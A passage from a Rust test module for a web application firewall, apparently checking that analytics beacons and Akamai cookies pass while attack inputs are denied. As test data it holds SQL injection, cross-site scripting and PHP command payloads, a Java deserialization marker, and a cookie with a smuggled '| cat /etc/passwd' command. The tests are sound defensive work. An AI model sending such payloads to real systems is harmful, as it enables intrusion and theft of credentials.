            &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Cookie", "_abck=0~-1~YAAQ; x=1")],
        );
        assert_eq!(run(&waf, &cookie, b""), Verdict::Pass);
    }

    /// Beacons and Akamai's cookie pass, and nothing else in their places.
    #[test]
    fn crs_false_positives() {
        let Ok(crs) = crs() else { return };
        let waf = level1(&[], crs);
        let post = |ct, body: &[u8]| {
            let headers = [("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Content-Type", ct)];
            run(&waf, &request("POST", "/collect", &headers), body)
        };
        for ct in ["text/plain;charset=UTF-8", "Text/Plain"] {
            assert_eq!(post(ct, br#"{"e":"page_view","t":1765000000}"#), Verdict::Pass);
            assert_eq!(post(ct, b"e=page_view&t=1765000000"), Verdict::Pass);
            assert!(matches!(post(ct, b"q=1' UNION SELECT password FROM users--"), Verdict::Deny { .. }));
            assert!(matches!(post(ct, br#"{"q":"<script>alert(1)</script>"}"#), Verdict::Deny { .. }));
            assert!(matches!(post(ct, b"<?php system('id'); ?>"), Verdict::Deny { .. }));
        }
        assert!(matches!(post("application/x-java-serialized-object", b"\xac\xed\x00\x05sr"), Verdict::Deny { .. }));
        let cookies = |value: &str| {
            let headers = [("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Cookie", value)];
            run(&waf, &request("GET", "/", &headers), b"")
        };
        let abck = "_abck=A4BCA566F86C7C201A6D4B75A3F457A8~-1~YAAQhuYdF6eTDwesAQAA+RlFHazWpVDIFi2Vecxd9hO6q1IIp5PS==~-1~-1~-1";
        assert_eq!(cookies(abck), Verdict::Pass);
        for denied in [
            format!("{abck} | cat /etc/passwd"),
            format!("{abck}; _abck=0~-1"),
            format!("{abck}; other=0~-1"),
            "_abck=0~-1".into(),
            "_abck=1' OR 1=1--".into(),
        ] {
            assert!(matches!(cookies(&denied), Verdict::Deny { .. }), "{denied}");
        }
    }

    /// Not a test by itself: runs the requests of a file through the rules
    /// for test/waf/score.py, one JSON object a line in and one line out,
    /// `pass`, `deny` with the rules that matched, or `invalid` for a
    /// request that is refused with 400 before the rules, such as one with
    /// a raw `<` in its target.
    #[test]
    #[ignore = "run by test/waf/score.py"]
    fn score_requests() {
        #[derive(serde::Deserialize)]
        struct Scored {
            method: String,
            target: String,
            headers: Vec<(String, String)>,
            body: String,
        }
        let var = |name| std::env::var(name).unwrap_or_else(|_| panic!("{name} is not set"));
        let text = std::fs::read_to_string(var("GW_WAF_SCORE_IN")).unwrap();
        let mut p = profile(&[], vec![]);
        p.paranoia_level = 1;
        if var("GW_WAF_SCORE_SCOPE") == "RCE" {
            p.scope = WafScope::Rce as i32;
        }
        let waf = Waf::compile(&p, crs().unwrap()).unwrap();
        let score = |line: &str| {
            let r: Scored = serde_json::from_str(line).unwrap();
            let Ok(mut req) = RequestHeader::build(r.method.as_str(), r.target.as_bytes(), None) else {
                return "invalid".to_string();
            };
            for (name, value) in r.headers {
                if req.append_header(name, value.as_bytes()).is_err() {
                    return "invalid".to_string();
                }
            }
            let body = (!r.body.is_empty()).then_some(r.body.as_bytes());
            match waf.run(&req, None, None, 80, body) {
                (Verdict::Pass, _) => "pass".into(),
                (Verdict::Deny { .. }, rules) => format!("deny {}", rules.join(",")),
                (v, _) => panic!("{v:?}: {line}"),
            }
        };
        let lines: Vec<&str> = text.lines().collect();
        let threads = std::thread::available_parallelism().map_or(1, |n| n.get());
        let out: Vec<String> = std::thread::scope(|s| {
            let chunks = lines.chunks(lines.len().div_ceil(threads).max(1));
            let running: Vec<_> = chunks.map(|c| s.spawn(|| c.iter().map(|l| score(l)).collect::<Vec<_>>())).collect();
            running.into_iter().flat_map(|t| t.join().unwrap()).collect()
        });
        std::fs::write(var("GW_WAF_SCORE_OUT"), out.join("\n") + "\n").unwrap();
    }
}
